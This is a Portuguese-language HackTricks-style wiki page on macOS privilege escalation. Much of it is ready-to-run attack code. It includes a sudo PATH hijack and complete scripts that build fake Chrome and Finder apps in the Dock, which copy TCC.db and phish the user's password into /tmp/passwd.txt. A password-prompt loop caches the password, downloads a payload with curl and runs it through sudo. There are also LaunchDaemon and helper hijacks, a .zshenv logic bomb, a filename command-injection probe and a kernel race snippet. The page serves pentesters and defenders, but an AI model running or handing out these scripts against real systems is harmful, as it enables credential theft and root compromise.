# <span class="translation-source-anchor" id="macos-privilege-escalation"></span>Escalonamento de privilégios no macOS

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="tcc-privilege-escalation"></span>Escalonamento de privilégios do TCC

Se você veio até aqui procurando escalonamento de privilégios do TCC, acesse:


{{#ref}}
macos-security-protections/macos-tcc/
{{#endref}}

## <span class="translation-source-anchor" id="linux-privesc"></span>Escalonamento de privilégios no Linux

Muitas técnicas de escalonamento de privilégios que afetam o Linux ou outros sistemas semelhantes ao Unix também se aplicam ao macOS. Consulte:


{{#ref}}
../../linux-hardening/linux-basics/linux-privilege-escalation/README.md
{{#endref}}

## <span class="translation-source-anchor" id="user-interaction"></span>Interação do usuário

### <span class="translation-source-anchor" id="sudo-hijacking"></span>Sequestro do Sudo

Você encontra a técnica original de [sequestro do Sudo na publicação sobre escalonamento de privilégios no Linux](../../linux-hardening/linux-basics/linux-privilege-escalation/index.html#sudo-hijacking).

No entanto, o macOS **mantém** o **`PATH`** do usuário quando ele executa **`sudo`**. Isso significa que outra forma de realizar esse ataque seria **sequestrar outros binários** que a vítima ainda executaria ao **usar o sudo:**

```bash
# Let's hijack ls in /opt/homebrew/bin, as this is usually already in the users PATH
cat > /opt/homebrew/bin/ls <<'EOF'
#!/bin/bash
if [ "$(id -u)" -eq 0 ]; then
    whoami > /tmp/privesc
fi
/bin/ls "$@"
EOF
chmod +x /opt/homebrew/bin/ls

# victim
sudo ls
```

Observe que é muito provável que um usuário que usa o terminal tenha o **Homebrew instalado**. Portanto, é possível sequestrar binários em **`/opt/homebrew/bin`**.

### <span class="translation-source-anchor" id="dock-impersonation"></span>Falsificação do Dock

Usando um pouco de **engenharia social** , você poderia **se passar, por exemplo, pelo Google Chrome** no Dock e, na verdade, executar seu próprio script:

{{#tabs}}
{{#tab name="Chrome Impersonation"}}
Algumas sugestões:

- Verifique se há um Chrome no Dock e, nesse caso, **remova** essa entrada e **adicione** a **falsa** **entrada do Chrome na mesma posição** na matriz do Dock.

<details>
<summary>Script de falsificação do Chrome no Dock</summary>

```bash
#!/bin/sh

# THIS REQUIRES GOOGLE CHROME TO BE INSTALLED (TO COPY THE ICON)
# If you want to removed granted TCC permissions: > delete from access where client LIKE '%Chrome%';

rm -rf /tmp/Google\ Chrome.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Google\ Chrome.app/Contents/MacOS
mkdir -p /tmp/Google\ Chrome.app/Contents/Resources

# Payload to execute
cat > /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main() {
    char *cmd = "open /Applications/Google\\\\ Chrome.app & "
                "sleep 2; "
                "osascript -e 'tell application \"Finder\"' -e 'set homeFolder to path to home folder as string' -e 'set sourceFile to POSIX file \"/Library/Application Support/com.apple.TCC/TCC.db\" as alias' -e 'set targetFolder to POSIX file \"/tmp\" as alias' -e 'duplicate file sourceFile to targetFolder with replacing' -e 'end tell'; "
                "PASSWORD=$(osascript -e 'Tell application \"Finder\"' -e 'Activate' -e 'set userPassword to text returned of (display dialog \"Enter your password to update Google Chrome:\" default answer \"\" with hidden answer buttons {\"OK\"} default button 1 with icon file \"Applications:Google Chrome.app:Contents:Resources:app.icns\")' -e 'end tell' -e 'return userPassword'); "
                "echo $PASSWORD > /tmp/passwd.txt";
    system(cmd);
    return 0;
}
EOF

gcc /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c -o /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome
rm -rf /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome.c

chmod +x /tmp/Google\ Chrome.app/Contents/MacOS/Google\ Chrome

# Info.plist
cat << 'EOF' > /tmp/Google\ Chrome.app/Contents/Info.plist
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>Google Chrome</string>
    <key>CFBundleIdentifier</key>
    <string>com.google.Chrome</string>
    <key>CFBundleName</key>
    <string>Google Chrome</string>
    <key>CFBundleVersion</key>
    <string>1.0</string>
    <key>CFBundleShortVersionString</key>
    <string>1.0</string>
    <key>CFBundleInfoDictionaryVersion</key>
    <string>6.0</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleIconFile</key>
    <string>app</string>
</dict>
</plist>
EOF

# Copy icon from Google Chrome
cp /Applications/Google\ Chrome.app/Contents/Resources/app.icns /tmp/Google\ Chrome.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/tmp/Google Chrome.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'
sleep 0.1
killall Dock
```

</details>

{{#endtab}}

{{#tab name="Finder Impersonation"}}
Algumas sugestões:

- Você **não pode remover o Finder do Dock**; portanto, se for adicioná-lo ao Dock, você pode colocar o Finder falso ao lado do verdadeiro. Para isso, é preciso **adicionar a entrada do Finder falso no início da matriz do Dock**.
- Outra opção é não colocá-lo no Dock e simplesmente abri-lo: “O Finder está pedindo para controlar o Finder” não é tão estranho.
- Outra opção para **escalar para root sem pedir** a senha usando uma caixa de diálogo horrível é fazer com que o Finder realmente peça a senha para executar uma ação privilegiada:
  - Peça ao Finder para copiar um novo arquivo **`/etc/pam.d`** **`sudo`** (a solicitação de senha indicará que “O Finder quer copiar sudo”).
  - Peça ao Finder para copiar um novo **plug-in de autorização** (você pode controlar o nome do arquivo para que a solicitação de senha indique que “O Finder quer copiar Finder.bundle”).

<details>
<summary>Script de falsificação do Finder no Dock</summary>

```bash
#!/bin/sh

# THIS REQUIRES Finder TO BE INSTALLED (TO COPY THE ICON)
# If you want to removed granted TCC permissions: > delete from access where client LIKE '%finder%';

rm -rf /tmp/Finder.app/ 2>/dev/null

# Create App structure
mkdir -p /tmp/Finder.app/Contents/MacOS
mkdir -p /tmp/Finder.app/Contents/Resources

# Payload to execute
cat > /tmp/Finder.app/Contents/MacOS/Finder.c <<'EOF'
#include <stdio.h>
#include <stdlib.h>
#include <unistd.h>

int main() {
    char *cmd = "open /System/Library/CoreServices/Finder.app & "
                "sleep 2; "
                "osascript -e 'tell application \"Finder\"' -e 'set homeFolder to path to home folder as string' -e 'set sourceFile to POSIX file \"/Library/Application Support/com.apple.TCC/TCC.db\" as alias' -e 'set targetFolder to POSIX file \"/tmp\" as alias' -e 'duplicate file sourceFile to targetFolder with replacing' -e 'end tell'; "
                "PASSWORD=$(osascript -e 'Tell application \"Finder\"' -e 'Activate' -e 'set userPassword to text returned of (display dialog \"Finder needs to update some components. Enter your password:\" default answer \"\" with hidden answer buttons {\"OK\"} default button 1 with icon file \"System:Library:CoreServices:Finder.app:Contents:Resources:Finder.icns\")' -e 'end tell' -e 'return userPassword'); "
                "echo $PASSWORD > /tmp/passwd.txt";
    system(cmd);
    return 0;
}
EOF

gcc /tmp/Finder.app/Contents/MacOS/Finder.c -o /tmp/Finder.app/Contents/MacOS/Finder
rm -rf /tmp/Finder.app/Contents/MacOS/Finder.c

chmod +x /tmp/Finder.app/Contents/MacOS/Finder

# Info.plist
cat << 'EOF' > /tmp/Finder.app/Contents/Info.plist
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN"
"http://www.apple.com/DTDs/PropertyList-1.0.dtd">
<plist version="1.0">
<dict>
    <key>CFBundleExecutable</key>
    <string>Finder</string>
    <key>CFBundleIdentifier</key>
    <string>com.apple.finder</string>
    <key>CFBundleName</key>
    <string>Finder</string>
    <key>CFBundleVersion</key>
    <string>1.0</string>
    <key>CFBundleShortVersionString</key>
    <string>1.0</string>
    <key>CFBundleInfoDictionaryVersion</key>
    <string>6.0</string>
    <key>CFBundlePackageType</key>
    <string>APPL</string>
    <key>CFBundleIconFile</key>
    <string>app</string>
</dict>
</plist>
EOF

# Copy icon from Finder
cp /System/Library/CoreServices/Finder.app/Contents/Resources/Finder.icns /tmp/Finder.app/Contents/Resources/app.icns

# Add to Dock
defaults write com.apple.dock persistent-apps -array-add '<dict><key>tile-data</key><dict><key>file-data</key><dict><key>_CFURLString</key><string>/tmp/Finder.app</string><key>_CFURLStringType</key><integer>0</integer></dict></dict></dict>'
sleep 0.1
killall Dock
```

</details>

{{#endtab}}
{{#endtabs}}

### <span class="translation-source-anchor" id="password-prompt-phishing--sudo-reuse"></span>Phishing de solicitação de senha + reutilização do sudo

Malware abusa frequentemente da interação do usuário para **capturar uma senha com capacidade de usar sudo** e reutilizá-la programaticamente. Um fluxo comum:

1. Identifique o usuário conectado com `whoami`.
2. **Repita as solicitações de senha em um loop** até que `dscl . -authonly "$user" "$pw"` retorne sucesso.
3. Armazene em cache a credencial (por exemplo, `/tmp/.pass`) e execute ações privilegiadas com `sudo -S` (senha via stdin).

Exemplo de cadeia mínima:

```bash
user=$(whoami)
while true; do
  read -s -p "Password: " pw; echo
  dscl . -authonly "$user" "$pw" && break
done
printf '%s\n' "$pw" > /tmp/.pass
curl -o /tmp/update https://example.com/update
printf '%s\n' "$pw" | sudo -S xattr -c /tmp/update && chmod +x /tmp/update && /tmp/update
```

A senha roubada pode então ser reutilizada para **limpar a quarentena do Gatekeeper com `xattr -c`**, copiar LaunchDaemons ou outros arquivos privilegiados e executar etapas adicionais sem interação.<sup>[[1]](#references)</sup>

#### <span class="translation-source-anchor" id="validating-captured-passwords-through-pam"></span>Validar senhas capturadas por meio do PAM

Uma solicitação de senha com aparência nativa e campo de texto seguro pode coletar uma senha candidata da conta e validá-la no próprio processo por meio do PAM, em vez de iniciar `dscl`, `security` ou `osascript`. O processo chamador inicia uma transação PAM com `pam_start`, fornece a senha candidata por meio de um callback de conversação, chama `pam_authenticate` e encerra a transação com `pam_end`. Uma verificação malsucedida pode retornar ao campo de senha; uma verificação bem-sucedida confirma a senha sem iniciar um processo de validação separado. A autenticação PAM, por si só, **não** eleva os privilégios do processo chamador nem autoriza operações privilegiadas.<sup>[[9]](#references)[[10]](#references)</sup>

Se as senhas de início de sessão e do Keychain forem iguais, a senha capturada também poderá ser usada em operações que exigem a senha atual do Keychain; consulte [Restrições de ACL e de lista de partições do Keychain](../macos-red-teaming/macos-keychain.md).<sup>[[10]](#references)</sup>

## <span class="translation-source-anchor" id="newer-macos-specific-vectors-20232026"></span>Vetores mais recentes específicos do macOS (2023–2026)

### <span class="translation-source-anchor" id="deprecated-authorizationexecutewithprivileges-still-usable"></span>`AuthorizationExecuteWithPrivileges`, obsoleto, ainda pode ser usado

`AuthorizationExecuteWithPrivileges` foi declarado obsoleto no 10.7, mas **ainda funciona no Sonoma/Sequoia**. Muitos atualizadores comerciais invocam `/usr/libexec/security_authtrampoline` com um caminho não confiável. Se o binário de destino puder ser gravado pelo usuário, você pode instalar um trojan e aproveitar a solicitação legítima:

```bash
# find vulnerable helper calls
log stream --info --predicate 'eventMessage CONTAINS "security_authtrampoline"'

# replace expected helper
cp /tmp/payload /Users/me/Library/Application\ Support/Target/helper
chmod +x /Users/me/Library/Application\ Support/Target/helper
# when the app updates, the root prompt spawns your payload
```

Combine com as **técnicas de disfarce acima** para exibir uma caixa de diálogo de senha convincente.


### <span class="translation-source-anchor" id="privileged-helper--xpc-triage"></span>Triagem de auxiliares privilegiados / XPC

Muitas vulnerabilidades modernas de escalonamento de privilégios em aplicativos de terceiros para macOS seguem o mesmo padrão: um **LaunchDaemon executado como root** expõe um **serviço Mach/XPC** em **`/Library/PrivilegedHelperTools`**, e então o auxiliar ou **não valida o cliente**, valida-o **tarde demais** (condição de corrida do PID) ou expõe um **método executado como root** que usa um **caminho/script controlado pelo usuário**. Essa é a classe de vulnerabilidade por trás de muitos problemas recentes em auxiliares de clientes VPN, inicializadores de jogos e atualizadores.<sup>[[2]](#references)</sup>

Lista rápida de verificação para triagem:

```bash
ls -l /Library/PrivilegedHelperTools /Library/LaunchDaemons
plutil -p /Library/LaunchDaemons/*.plist 2>/dev/null | rg 'MachServices|Program|ProgramArguments|Label'
for f in /Library/PrivilegedHelperTools/*; do
  echo "== $f =="
  codesign -dvv --entitlements :- "$f" 2>&1 | rg 'identifier|TeamIdentifier|com.apple'
  strings "$f" | rg 'NSXPC|xpc_connection|AuthorizationCopyRights|authTrampoline|/Applications/.+\.sh'
done
```

Preste atenção especial aos auxiliares que:

- continuam aceitando solicitações **após a desinstalação** porque o job permaneceu carregado no `launchd`
- executam scripts ou leem configurações de **`/Applications/...`** ou de outros caminhos nos quais usuários sem privilégios de root podem gravar
- depender de validação de pares baseada em **PID** ou apenas em **identificador de pacote** , que pode estar sujeita a condições de corrida

Para saber mais sobre falhas de autorização em auxiliares, consulte [esta página](macos-proces-abuse/macos-ipc-inter-process-communication/macos-xpc/macos-xpc-authorization.md).

### <span class="translation-source-anchor" id="filesystem-paths-passed-to-a-root-shell"></span>Caminhos do sistema de arquivos passados a um shell com privilégios de root

Um agente privilegiado de monitoramento de arquivos pode transformar a criação de um arquivo comum em execução de código se formatar o caminho `srcFile` ou `trgfile` do evento em um comando e executá-lo com `NSTask` como `/bin/bash -c`. Nas versões 4.4.3.148–5.0.1 do agente Proofpoint ITM para macOS relatadas, o serviço FAM com privilégios de root fazia isso quando o OneDrive Known Folder Move (KFM) informava alterações em `~/Documents` ou `~/Desktop` gerenciados. Aspas duplas ao redor do caminho **não** o protegiam: o Bash ainda avalia `$(...)` e crases dentro de aspas duplas.<sup>[[11]](#references)</sup>

Para um teste autorizado, confirme que o FAM é executado como root e recebe eventos de um diretório gerenciado pelo OneDrive KFM. O nome de arquivo controlado precisa conter literalmente a sintaxe do shell, sem executá-la no shell que o cria. Um nome de arquivo não pode conter `/`, portanto uma substituição que inclua um caminho não pode ser usada como um único nome de arquivo. Verifique a identidade efetiva do serviço, em vez de inferi-la pela propriedade de um arquivo marcador.<sup>[[11]](#references)</sup>

**Sonda de nome de arquivo que não funciona:** O exemplo abaixo não cria o arquivo pretendido. O `/` na substituição literal é tratado como separador de caminho, não como parte de um nome de arquivo, portanto a leitura final não consegue comprovar a execução como root.<sup>[[11]](#references)</sup>

```bash
touch "$HOME/Documents/"'$(id > /tmp/fam-root-proof)'
cat /tmp/fam-root-proof
```

O mesmo erro de passar um caminho ao shell também ocorria durante as verificações de rótulos do Microsoft Information Protection (MIP) em arquivos `.docx`, `.xlsx` e `.pptx`: `OITMIPLabels.initWithFile:` construía um comando do shell para `/usr/bin/file`, enquanto `getXMLFromDoc:` construía um para `unzip -p` e `docProps/custom.xml`. Este é um **gatilho alternativo para a mesma injeção**, não um primitivo de exploração separado; confirme que o recurso de processamento de rótulos realmente trata o arquivo controlado antes de testá-lo.<sup>[[11]](#references)</sup>

Para análise binária, inspecione os pontos de chamada de `NSTask setLaunchPath:` no agente Mach-O ARM64, acompanhe os usos da string `/bin/bash` e rastreie os argumentos de `NSString stringWithFormat:` até os caminhos de eventos do sistema de arquivos ou de documentos. Use `fs_usage` para correlacionar a criação do arquivo, a entrega pelo FileProvider e o processamento pelo serviço. Os métodos relatados compartilhavam o padrão de inicialização do shell; consulte [inspeção de aplicativos do macOS](macos-apps-inspecting-debugging-and-fuzzing/index.html#fs_usage) para obter noções básicas de rastreamento.<sup>[[11]](#references)</sup>

### <span class="translation-source-anchor" id="packagekit-script-environment-inheritance-cve-2024-27822"></span>Herança do ambiente de scripts do PackageKit (CVE-2024-27822)

Até a Apple corrigir o problema no **Sonoma 14.5**, no **Ventura 13.6.7** e no **Monterey 12.7.5**, instalações iniciadas pelo usuário por meio de **`Installer.app`** / **`PackageKit.framework`** podiam executar **scripts PKG como root dentro do ambiente do usuário atual**. Isso significa que um pacote que use **`#!/bin/zsh`** carregaria o **`~/.zshenv`** do invasor e o executaria como **root** quando a vítima instalasse o pacote.<sup>[[3]](#references)</sup>

Isso é especialmente interessante como **bomba lógica**: basta obter acesso inicial à conta do usuário e a um arquivo de inicialização do shell com permissão de gravação; depois, é só aguardar que o usuário execute qualquer instalador vulnerável baseado em **zsh** . Isso **não** se aplica, em geral, a implantações de **MDM/Munki** , pois elas são executadas no ambiente do usuário root.<sup>[[3]](#references)</sup>

```bash
# inspect a vendor pkg for shell-based install scripts
pkgutil --expand-full Target.pkg /tmp/target-pkg
find /tmp/target-pkg -type f \( -name preinstall -o -name postinstall \) -exec head -n1 {} \;
rg -n '^#!/bin/(zsh|bash)' /tmp/target-pkg

# logic bomb example for vulnerable zsh-based installers
echo 'id > /tmp/pkg-root' >> ~/.zshenv
```

Se quiser uma análise mais aprofundada dos abusos específicos de instaladores, consulte também [esta página](macos-files-folders-and-binaries/macos-installers-abuse.md).

### <span class="translation-source-anchor" id="installer-destination-collision-via-localized"></span>Colisão de destino do instalador via `.localized`

Alguns instaladores de terceiros registram um LaunchDaemon de root cujo executável é referenciado por um caminho fixo dentro de `/Applications/Target.app`. Se um invasor puder criar primeiro esse pacote de aplicativos com um **identificador de pacote diferente**, o Installer poderá preservar a isca e colocar o aplicativo real em `/Applications/Target.localized/Target.app`. O daemon continua apontando para o caminho original. Assim, um executável controlado pelo invasor dentro do pacote-isca poderá ser executado posteriormente como root.<sup>[[8]](#references)</sup>

Os pré-requisitos importantes são:<sup>[[8]](#references)</sup>

1. O invasor pode criar ou controlar o caminho esperado do aplicativo.
2. O pacote não remove o pacote de aplicativos conflitante.
3. A tarefa privilegiada usa um caminho codificado diretamente dentro desse pacote de aplicativos.
4. O usuário ou um fluxo de trabalho MDM instala o pacote e registra a tarefa.

Procure pacotes de aplicativos realocados e, em seguida, examine os destinos dos LaunchDaemons com o loop de enumeração da próxima seção:<sup>[[8]](#references)</sup>

```bash
find /Applications -type d -name '*.localized' -prune -print
for app in /Applications/*.app; do
  [ -d "$app" ] && stat -f '%Su:%Sg %Sp %N' "$app"
done
```

Um instalador mais seguro resolve a localização final do pacote de aplicativos e mantém os executáveis privilegiados em um local pertencente ao root, como `/Library/PrivilegedHelperTools`. Ele também deve verificar a propriedade e a assinatura de código antes de registrar ou iniciar a tarefa.<sup>[[8]](#references)</sup>

### <span class="translation-source-anchor" id="writable-launchdaemon-target-hijack"></span>Sequestro de destino gravável de LaunchDaemon

Um plist de LaunchDaemon pode pertencer ao root, enquanto sua entrada `Program` ou a primeira entrada de `ProgramArguments` aponta para um diretório gravável pelo usuário. Verifique o **caminho inteiro**, não apenas as permissões do executável. Se o diretório pai for gravável, um invasor poderá renomear um executável pertencente ao root e criar um substituto no mesmo caminho. O substituto será executado como root na próxima vez que a tarefa for iniciada. Uma reinicialização ou uma reinicialização normal do serviço é suficiente. O atacante não precisa de permissão para executar `launchctl bootstrap` no domínio do sistema.<sup>[[7]](#references)</sup>

Enumere primeiro cada alvo e seu pai imediato:<sup>[[7]](#references)</sup>

```bash
for p in /Library/LaunchDaemons/*.plist; do
  target=$(plutil -extract Program raw -o - "$p" 2>/dev/null)
  [ -n "$target" ] ||
    target=$(plutil -extract ProgramArguments.0 raw -o - "$p" 2>/dev/null)
  [ -n "$target" ] || continue
  printf '\n%s -> %s\n' "$p" "$target"
  ls -ld "$target" "$(dirname "$target")" 2>/dev/null
done
```

Quando o arquivo ou seu diretório pai puder ser gravado, preserve o binário original e substitua o caminho por uma carga executável. Em seguida, aguarde o daemon já carregado reiniciar.<sup>[[7]](#references)</sup>

```bash
target=/path/from/the/plist
mv "$target" "$target.real"
cp /tmp/payload "$target"
chmod 755 "$target"
```

### <span class="translation-source-anchor" id="xnu-smr-credential-pointer-race-cve-2025-24118"></span>Condição de corrida no ponteiro de credenciais do XNU SMR (CVE-2025-24118)

O caminho vulnerável `kauth_cred_proc_update` atualizava `proc_ro.p_ucred` com a API não atômica `zalloc_ro_mut`, enquanto os leitores SMR carregavam o ponteiro sem bloqueio. O gatilho público usa um binário setgid especialmente preparado. Uma thread alterna entre seus IDs de grupo real e efetivo enquanto outra thread entra repetidamente em uma chamada de sistema, como `getgid()`.<sup>[[4]](#references)</sup>

```c
// Writer thread inside a setgid binary
while (1) {
    setgid(real_gid);
    setgid(effective_gid);
}
// Reader thread
while (1) observed_gid = getgid();
```

Trate isso como uma **primitiva de condição de corrida**, não como uma exploração de root pronta para uso. A PoC publicada demonstra um ponteiro de credenciais parcialmente gravado. Geralmente, isso termina em um kernel panic. O pesquisador só reproduziu a corrupção em Intel e não forneceu controle determinístico sobre o objeto de credenciais resultante. A Apple alterou a atualização para usar uma troca atômica de ponteiro no macOS 15.3.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="sip-bypass-via-migration-assistant-migraine-cve-2023-32369"></span>Contorno do SIP pelo Assistente de Migração ("Migraine", CVE-2023-32369)

Mesmo que você já tenha acesso root, o SIP ainda impede gravações em locais do sistema. A vulnerabilidade **Migraine** abusa do direito do Assistente de Migração `com.apple.rootless.install.heritable` para iniciar um processo filho que herda o contorno do SIP e sobrescreve caminhos protegidos (por exemplo, `/System/Library/LaunchDaemons`).<sup>[[5]](#references)</sup> A cadeia:

1. Obtenha acesso root em um sistema em execução.
2. Acione `systemmigrationd` com um estado criado especialmente para executar um binário controlado pelo atacante.
3. Use o direito herdado para corrigir arquivos protegidos pelo SIP, mantendo as alterações mesmo após a reinicialização.

### <span class="translation-source-anchor" id="nspredicatexpc-expression-smuggling-cve-2023-2353023531-bug-class"></span>Injeção de expressões NSPredicate/XPC (classe de vulnerabilidade CVE-2023-23530/23531)

Vários daemons da Apple aceitam objetos **NSPredicate** por XPC e validam apenas o campo `expressionType`, que é controlado pelo atacante. Ao criar um predicado que avalia seletores arbitrários, é possível obter **execução de código em serviços XPC de root/sistema** (por exemplo, `coreduetd`, `contextstored`). Quando combinado com uma evasão inicial do sandbox de um app, isso permite **elevação de privilégios sem avisos ao usuário**. Procure endpoints XPC que desserializam predicados e não contam com um visitor robusto.<sup>[[6]](#references)</sup>

## <span class="translation-source-anchor" id="tcc---root-privilege-escalation"></span>TCC — Elevação de privilégios de root

### <span class="translation-source-anchor" id="cve-2020-9771---mount_apfs-tcc-bypass-and-privilege-escalation"></span>CVE-2020-9771 — contorno do TCC e elevação de privilégios por meio de mount_apfs

**Qualquer usuário** (mesmo sem privilégios) pode criar e montar um snapshot do Time Machine com `-o noowners` e **acessar TODOS os arquivos** desse snapshot, contornando as verificações de propriedade no volume ativo. O único privilégio necessário é que o aplicativo usado (como o `Terminal`) tenha **Acesso total ao disco** (`kTCCServiceSystemPolicyAllfiles`).

Os comandos e a explicação completa estão na página sobre contornos do TCC:

{{#ref}}
macos-security-protections/macos-tcc/macos-tcc-bypasses/README.md
{{#endref}}

## <span class="translation-source-anchor" id="sensitive-information"></span>Informações confidenciais

Isso pode ser útil para elevar privilégios:


{{#ref}}
macos-files-folders-and-binaries/macos-sensitive-locations.md
{{#endref}}

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="references"></span>Referências

- [1] [Pentest Partners - 2025, o ano do infostealer](https://www.pentestpartners.com/security-blog/2025-the-year-of-the-infostealer/)
- [2] [CVE-2024-30165: escalonamento local de privilégios no AWS Client VPN para macOS](https://blog.emkay64.com/macos/CVE-2024-30165-finding-and-exploiting-aws-client-vpn-on-macos-for-local-privilege-escalation/)
- [3] [CVE-2024-27822: escalonamento de privilégios no PackageKit do macOS](https://khronokernel.com/macos/2024/06/03/CVE-2024-27822.html)
- [4] [TRAVERTINE: CVE-2025-24118](https://jprx.io/cve-2025-24118/)
- [5] [Contorno do SIP "Migraine" da Microsoft (CVE-2023-32369)](https://www.microsoft.com/en-us/security/blog/2023/05/30/new-macos-vulnerability-migraine-could-bypass-system-integrity-protection/)
- [6] [Trellix Advanced Research Center - Uma nova classe de falhas de escalonamento de privilégios no macOS e iOS (CVE-2023-23530/23531)](https://www.trellix.com/en-sg/blogs/research/trellix-advanced-research-center-discovers-a-new-privilege-escalation-bug-class-on-macos-and-ios/)
- [7] [Sequestro de LaunchDaemon: escalonamento de privilégios e persistência por meio de permissões inseguras de pastas](https://bradleyjkemp.dev/post/launchdaemon-hijacking/)
- [8] [LPE no macOS por meio do diretório .localized](https://theevilbit.github.io/posts/localized/)
- [9] [Jamf Threat Labs - PamStealer: malware para macOS disfarçado de aplicativo gerenciador da área de transferência](https://www.jamf.com/blog/pamstealer-macos-infostealer-applescript-rust/)
- [10] [Kaspersky Securelist - MacSync sob análise](https://securelist.com/macsync-new-version/121383/)
- [11] [Bishop Fox - injeção de comandos como root no macOS via FAM no Proofpoint ITM](https://bishopfox.com/blog/proofpoint-itm-4-4-3-148-5-0-1)
